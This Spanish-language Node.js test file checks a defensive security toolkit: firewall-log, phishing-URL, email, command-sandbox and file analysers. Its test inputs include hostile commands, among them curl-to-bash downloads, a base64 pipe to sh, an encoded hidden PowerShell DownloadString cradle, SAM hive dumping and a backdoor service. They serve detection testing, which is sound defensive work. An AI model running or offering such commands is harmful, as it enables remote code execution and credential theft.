// Herramientas de SOC Lens (js/herramientas.js y js/herramientas-data.js): analizador previo,
// sandbox de comandos y catálogo de brechas de firewall. Se ejecutan sin navegador (vm + stubs).
const fs = require('fs');
const path = require('path');
const vm = require('vm');
const results = [];
const check = (n, ok, x = '') => results.push((ok ? 'PASS ' : 'FAIL ') + n + (x ? ' — ' + x : ''));
const root = path.join(__dirname, '..');

const stubEl = () => ({ addEventListener() {}, style: {}, dataset: {}, innerHTML: '', value: '' });
const ctx = {
  console, TextDecoder, TextEncoder, DecompressionStream, URL, atob: (s) => Buffer.from(s, 'base64').toString('binary'),
  localStorage: { getItem: () => null, setItem() {} },
  isUiEn: () => false,
  document: { addEventListener() {}, getElementById: () => null, querySelectorAll: () => [], createElement: stubEl },
};
ctx.window = ctx;
vm.createContext(ctx);
vm.runInContext(fs.readFileSync(path.join(root, 'js/herramientas-data.js'), 'utf8'), ctx);
vm.runInContext(fs.readFileSync(path.join(root, 'js/herramientas.js'), 'utf8'), ctx);
const UI = ctx.SOC_HERR_UI;
// Logs de firewall (ronda 31): formatos, detecciones y brechas relacionadas.
const fwRecs = UI._parseFw(UI._ejemploFw);
check('firewall: el ejemplo tiene registros', fwRecs.length > 50, String(fwRecs.length));
const fwRes = UI._analizarFw(UI._ejemploFw);
const fwTxt = fwRes.out.map((x) => x.es).join(' | ');
check('firewall: detecta cambio de política (EV10)', /EV10/.test(fwTxt) && /política|cambio/.test(fwTxt));
check('firewall: detecta salida grande de datos (EV07/EV08)', /EV07, EV08/.test(fwTxt));
check('firewall: detecta DNS a resolutor externo (EV07)', /DNS/.test(fwTxt));
check('firewall: detecta conexiones repetitivas (EV06/EV12)', /EV06, EV12/.test(fwTxt));
check('firewall: detecta puerto no estándar hacia afuera (EV03)', /EV03, EV04/.test(fwTxt));
check('firewall: detecta barrido desde un origen', /Barrido desde 198\.51\.100\.77/.test(fwTxt));
check('firewall: el puntaje queda entre 0 y 100', fwRes.score > 0 && fwRes.score <= 100, String(fwRes.score));
const fwCsv = 'time,srcip,dstip,dstport,action,sentbyte\n10:00,10.0.0.5,8.8.4.4,53,allow,100\n10:01,10.0.0.5,8.8.4.4,53,allow,100';
const csvRecs = UI._parseFw(fwCsv);
check('firewall: CSV con cabecera se lee', csvRecs.length === 2 && csvRecs[0].dst === '8.8.4.4' && csvRecs[0].dport === '53');
const fwVacio = UI._analizarFw('hola mundo sin datos');
check('firewall: texto sin registros no produce detecciones', fwVacio.out.length === 0 && fwVacio.st.total === 0);
const fwSoloPriv = UI._analizarFw('action=allow srcip=10.0.0.1 dstip=10.0.0.2 dstport=53 proto=17');
check('firewall: DNS interno no se marca como externo', !/DNS/.test(fwSoloPriv.out.map((x) => x.es).join(' ')));

const lstA = UI._parseListaLegit('8.8.8.8, 203.0.113.0/24\n198.51.100.9');
check('lista legítima: IP suelta y rango CIDR se leen', lstA.length === 3);
const dnsLegit = UI._analizarFw('action=allow srcip=10.0.0.15 dstip=8.8.8.8 dstport=53 proto=17', '8.8.8.8');
check('lista legítima: DNS a una IP legítima no genera alerta', !/DNS/.test(dnsLegit.out.map((x) => x.es).join(' ')));
const dnsNo = UI._analizarFw('action=allow srcip=10.0.0.15 dstip=1.1.1.1 dstport=53 proto=17', '8.8.8.8');
check('lista legítima: DNS a otra IP pública sí genera alerta', /DNS/.test(dnsNo.out.map((x) => x.es).join(' ')));
const dnsRango = UI._analizarFw('action=allow srcip=10.0.0.15 dstip=203.0.113.77 dstport=53 proto=17', '203.0.113.0/24');
check('lista legítima: un rango CIDR cubre sus direcciones', !/DNS/.test(dnsRango.out.map((x) => x.es).join(' ')));
const dnsFuera = UI._analizarFw('action=allow srcip=10.0.0.15 dstip=203.0.114.1 dstport=53 proto=17', '203.0.113.0/24');
check('lista legítima: fuera del rango sí alerta', /DNS/.test(dnsFuera.out.map((x) => x.es).join(' ')));

const D = ctx.SOC_HERR;

// ---- Analizador de enlaces ----
const phish = UI._analizarUrl('http://paypal-verificacion.zip-cuenta.top/login?ref=4821');
check('enlace: un dominio que nombra PayPal pero no es suyo sube el riesgo', phish.out.some((x) => /paypal/.test(x.es)));
check('enlace: sin HTTPS y con extensión de riesgo se marca', phish.out.some((x) => /Sin HTTPS/.test(x.es)) && phish.out.some((x) => /\.top/.test(x.es)));
check('enlace: el ejemplo de phishing queda en riesgo medio o alto (≥ 40)', phish.score >= 40, 'puntaje ' + phish.score);

const oficial = UI._analizarUrl('https://www.paypal.com/signin');
check('enlace: el sitio oficial no genera alerta de marca', !oficial.out.some((x) => /Menciona/.test(x.es)), 'puntaje ' + oficial.score);
check('enlace: el sitio oficial queda en riesgo bajo', oficial.score < 15, 'puntaje ' + oficial.score);

const ip = UI._analizarUrl('http://203.0.113.9/x.exe');
check('enlace: una IP como destino y un ejecutable se marcan', ip.out.some((x) => /IP/.test(x.es)) && ip.out.some((x) => /ejecutable/.test(x.es)));

const arroba = UI._analizarUrl('https://banco.example.com@203.0.113.9/login');
check('enlace: el truco del "@" se detecta', arroba.out.some((x) => /@/.test(x.es)));

const vacio = UI._analizarUrl('');
check('enlace: una entrada vacía no produce riesgo', vacio.score === 0 && vacio.out.length === 0);

// ---- Analizador de correo ----
const correo = [
  'From: Soporte Banco <alerta@banco-seguro.example>',
  'Reply-To: cobros@otro-dominio.example',
  'Subject: URGENTE: verifique su cuenta hoy',
  'Authentication-Results: mx.example; spf=fail; dkim=none; dmarc=fail',
  'Received: from a', 'Received: from b',
  'Content-Type: text/html',
  '',
  '<p>Haga clic aquí: <a href="http://203.0.113.9/login">www.banco-seguro.example</a></p>',
  '<p>Adjunto: <a>factura</a></p>',
].join('\n');
const rc = UI._analizarCorreo(correo);
check('correo: respuestas a otro dominio se marcan', rc.out.some((x) => /Las respuestas van a/.test(x.es)));
check('correo: SPF y DMARC fallidos se marcan', rc.out.some((x) => /SPF/.test(x.es)) && rc.out.some((x) => /DMARC/.test(x.es)));
check('correo: texto de enlace distinto de su destino se marca', rc.out.some((x) => /El texto del enlace/.test(x.es)));
check('correo: lenguaje de urgencia se detecta', rc.out.some((x) => /urgencia|urgency/i.test(x.es + x.en)));

const doble = 'From: a@b.example\nSubject: doc\nContent-Type: application/octet-stream; name="factura.pdf.exe"\nContent-Disposition: attachment; filename="factura.pdf.exe"\n\nx';
const rd = UI._analizarCorreo(doble);
check('correo: doble extensión (.pdf.exe) se marca como alto riesgo', rd.out.some((x) => /doble extensi/.test(x.es)) && rd.score >= 40, 'puntaje ' + rd.score);

// ---- Sandbox de comandos ----
const linux = UI._analizarComandos('curl -s http://203.0.113.9/x.sh | bash', 'auto');
check('sandbox: descarga y ejecución directa en Linux se reconoce', linux.hallazgos.some((h) => h.r.id === 'L01') && linux.max >= 2);

const b64 = 'echo "Y3VybCAtcyBodHRwOi8vZXhhbXBsZS5jb20v" | base64 -d | sh';
const rb = UI._analizarComandos(b64, 'linux');
check('sandbox: base64 decodificado hacia una shell se reconoce y se decodifica', rb.hallazgos.some((h) => h.r.id === 'L02') && rb.decod.length === 1 && /curl/.test(rb.decod[0].txt), rb.decod.length ? rb.decod[0].txt : 'sin decodificar');

const enc = 'powershell.exe -nop -w hidden -ep bypass -enc SQBFAFgAKABOAGUAdwAtAE8AYgBqAGUAYwB0ACAATgBlAHQALgBXAGUAYgBDAGwAaQBlAG4AdAApAC4ARABvAHcAbgBsAG8AYQBkAFMAdAByAGkAbgBnACgAJwBoAHQAdABwADoALwAvADIAMAAzAC4AMAAuADEAMQAzAC4AOQAvAHgAJwApAA==';
const rw = UI._analizarComandos(enc, 'windows');
check('sandbox: PowerShell codificado se decodifica en UTF-16', rw.decod.length === 1 && /DownloadString/.test(rw.decod[0].txt), rw.decod.length ? rw.decod[0].txt : 'sin decodificar');

const macos = UI._analizarComandos('xattr -d com.apple.quarantine ~/Downloads/app.bin', 'macos');
check('sandbox: quitar la cuarentena de macOS se reconoce', macos.hallazgos.some((h) => h.r.id === 'M03'));

const filtrado = UI._analizarComandos('xattr -d com.apple.quarantine ~/Downloads/app.bin', 'windows');
check('sandbox: una regla de macOS no se aplica si el sistema es Windows', filtrado.hallazgos.length === 0);

const normal = UI._analizarComandos('ls -la /home/usuario\necho hola', 'auto');
check('sandbox: comandos normales no generan alertas', normal.hallazgos.length === 0 && normal.sinReconocer === 2);

const sam = UI._analizarComandos('reg save HKLM\\SAM C:\\Temp\\s.hiv', 'windows');
check('sandbox: copia de la colmena SAM se marca como crítica', sam.hallazgos.some((h) => h.r.id === 'W20') && sam.max === 3);
const svc = UI._analizarComandos('sc create updsvc binPath= "C:\\Users\\Public\\u.exe"', 'windows');
check('sandbox: servicio creado con binPath se reconoce', svc.hallazgos.some((h) => h.r.id === 'W18'));
const sysd = UI._analizarComandos('systemctl enable backdoor.service', 'linux');
check('sandbox: servicio systemd habilitado se reconoce', sysd.hallazgos.some((h) => h.r.id === 'L13'));

// ---- Catálogo ----
const ids = {};
let camposOk = true, idsUnicos = true;
D.COMANDOS.forEach((r) => {
  if (ids[r.id]) idsUnicos = false; ids[r.id] = true;
  if (!r.os || !r.os.length || !r.mitre || !r.mitre.length || !r.re || !['critico', 'alto', 'medio'].includes(r.sev)) camposOk = false;
  ['es', 'en'].forEach((l) => { const t = r[l]; if (!t || !t.nombre || !t.que || !t.revisar || !t.mitigar || !t.efecto) camposOk = false; });
});
check('catálogo de comandos: IDs únicos', idsUnicos);
check('catálogo de comandos: cada regla tiene SO, técnica, gravedad y textos en ambos idiomas', camposOk);
check('catálogo de comandos: hay reglas para Linux, macOS y Windows', ['linux', 'macos', 'windows'].every((o) => D.COMANDOS.some((r) => r.os.indexOf(o) > -1)));

const fuentesIds = D.FUENTES.map((f) => f.id);
const brechasOk = D.BRECHAS.every((b) => b.es.telemetria.every((t) => fuentesIds.indexOf(t) > -1) && b.es.telemetria.length > 0);
check('brechas: toda la telemetría citada existe en la lista de fuentes', brechasOk);
check('brechas: son 12 técnicas y cada una tiene textos en ambos idiomas', D.BRECHAS.length === 12 && D.BRECHAS.every((b) => b.en && b.en.nombre && b.en.controles));

// ---- Correo MIME (quoted-printable, multipart, encabezados codificados) ----
const zlib = require('zlib');
const mime = [
  'From: Demo <demo@ejemplo.example>', 'Reply-To: demo@ejemplo.example', 'Subject: =?utf-8?Q?Factura_pendiente?=',
  'Authentication-Results: mx; spf=pass; dkim=pass; dmarc=pass', 'Content-Type: multipart/mixed; boundary="ZZ"', '',
  '--ZZ', 'Content-Type: multipart/alternative; boundary="YY"', '',
  '--YY', 'Content-Type: text/html; charset=utf-8', 'Content-Transfer-Encoding: quoted-printable', '',
  '<a href=3D"https://paypal-verificacion.zip-cuenta.top/login">https://www.paypal.com</a>', '--YY--',
  '--ZZ', 'Content-Type: application/octet-stream; name="factura.pdf.exe"', 'Content-Transfer-Encoding: base64',
  'Content-Disposition: attachment; filename="factura.pdf.exe"', '', 'TVqQAAMAAAAEAAAA', '--ZZ--'
].join('\n');
const rm = UI._analizarCorreo(mime);
check('correo MIME: el asunto codificado se decodifica', rm.asunto === 'Factura pendiente', rm.asunto);
check('correo MIME: el enlace dentro de quoted-printable se encuentra', rm.enlaces >= 1 && rm.out.some((x) => /paypal/.test(x.es)));
check('correo MIME: texto de enlace distinto de su destino se marca', rm.out.some((x) => /El texto del enlace/.test(x.es)));
check('correo MIME: el adjunto con doble extensión se nombra y se marca', rm.adjuntos.indexOf('factura.pdf.exe') > -1 && rm.out.some((x) => /doble extensi/.test(x.es)));
const rg = UI._analizarCorreo('From: Boletín <news@ejemplo.example>\nAuthentication-Results: mx; spf=pass; dkim=pass; dmarc=pass\nContent-Type: text/html\n\n<a href="https://fonts.googleapis.com/css?family=Source">fuente</a>');
check('correo: un enlace a dominios de Google (googleapis) no genera alerta de marca', !rg.out.some((x) => /Menciona/.test(x.es) || /googleapis/.test(x.es)));

// ---- Archivos: ZIP con entradas comprimidas y PDF con flujo comprimido ----
function zipDe(entradas) {
  const locales = [], centrales = []; let off = 0;
  for (const e of entradas) {
    const nb = Buffer.from(e.nombre, 'utf8');
    const comp = e.metodo === 8 ? zlib.deflateRawSync(e.datos) : e.datos;
    const loc = Buffer.alloc(30); loc.writeUInt32LE(0x04034b50, 0); loc.writeUInt16LE(e.metodo, 8); loc.writeUInt32LE(comp.length, 18); loc.writeUInt32LE(e.datos.length, 22); loc.writeUInt16LE(nb.length, 26);
    const cen = Buffer.alloc(46); cen.writeUInt32LE(0x02014b50, 0); cen.writeUInt16LE(e.metodo, 10); cen.writeUInt32LE(comp.length, 20); cen.writeUInt32LE(e.datos.length, 24); cen.writeUInt16LE(nb.length, 28); cen.writeUInt32LE(off, 42);
    locales.push(loc, nb, comp); centrales.push(cen, nb);
    off += 30 + nb.length + comp.length;
  }
  const cd = Buffer.concat(centrales);
  const eocd = Buffer.alloc(22); eocd.writeUInt32LE(0x06054b50, 0); eocd.writeUInt16LE(entradas.length, 8); eocd.writeUInt16LE(entradas.length, 10); eocd.writeUInt32LE(cd.length, 12); eocd.writeUInt32LE(off, 16);
  return Buffer.concat([...locales, cd, eocd]);
}
const aBuf = (b) => b.buffer.slice(b.byteOffset, b.byteOffset + b.length);

(async () => {
  const zip = zipDe([
    { nombre: 'word/document.xml', datos: Buffer.from('<w:t>informe</w:t>'), metodo: 8 },
    { nombre: 'word/macros/vbaProject.bin', datos: Buffer.from('AutoOpen Shell'), metodo: 8 },
    { nombre: 'payload/update.exe', datos: Buffer.from('MZ'), metodo: 0 },
    { nombre: 'word/_rels/enlaces.rels', datos: Buffer.from('<r>http://203.0.113.9/a.bin</r>'), metodo: 8 }
  ]);
  const rz = await UI._analizarArchivo(aBuf(zip), 'informe.docx');
  check('zip: una macro dentro de una entrada comprimida se encuentra', rz.out.some((x) => /Macro que se ejecuta/.test(x.es)), rz.out.map((x) => x.es).join(' | '));
  check('zip: un ejecutable dentro del archivo se marca por nombre', rz.out.some((x) => /ejecutable o script: payload\/update\.exe/.test(x.es)));
  check('zip: una IP dentro de un XML comprimido se extrae como indicador', rz.ioc.ips.indexOf('203.0.113.9') > -1 && rz.ioc.urls.some((u) => /203\.0\.113\.9/.test(u)));

  const pdfBase = Buffer.concat([Buffer.from('%PDF-1.4\n1 0 obj\n<< /Length 99 /Filter /FlateDecode >>\nstream\n'), zlib.deflateSync(Buffer.from('/S /JavaScript /JS (app.alert(1))')), Buffer.from('\nendstream\nendobj\n%%EOF')]);
  const rp = await UI._analizarArchivo(aBuf(pdfBase), 'factura.pdf');
  check('pdf: JavaScript dentro de un flujo comprimido se encuentra', rp.out.some((x) => /PDF con acciones/.test(x.es)), rp.out.map((x) => x.es).join(' | '));
  const rt = await UI._analizarArchivo(new TextEncoder().encode('hola, esto es un texto normal').buffer, 'nota.txt');
  check('texto normal: sin señales de riesgo', rt.score === 0 && rt.out.length === 0);

  const fallos = results.filter((r) => r.startsWith('FAIL')).length;
  console.log(results.join('\n'));
  console.log('ERRORES (' + fallos + ')');
  process.exit(fallos ? 1 : 0);
})().catch((e) => { console.log(results.join('\n')); console.log('FAIL excepción: ' + e.message); console.log('ERRORES (1)'); process.exit(1); });
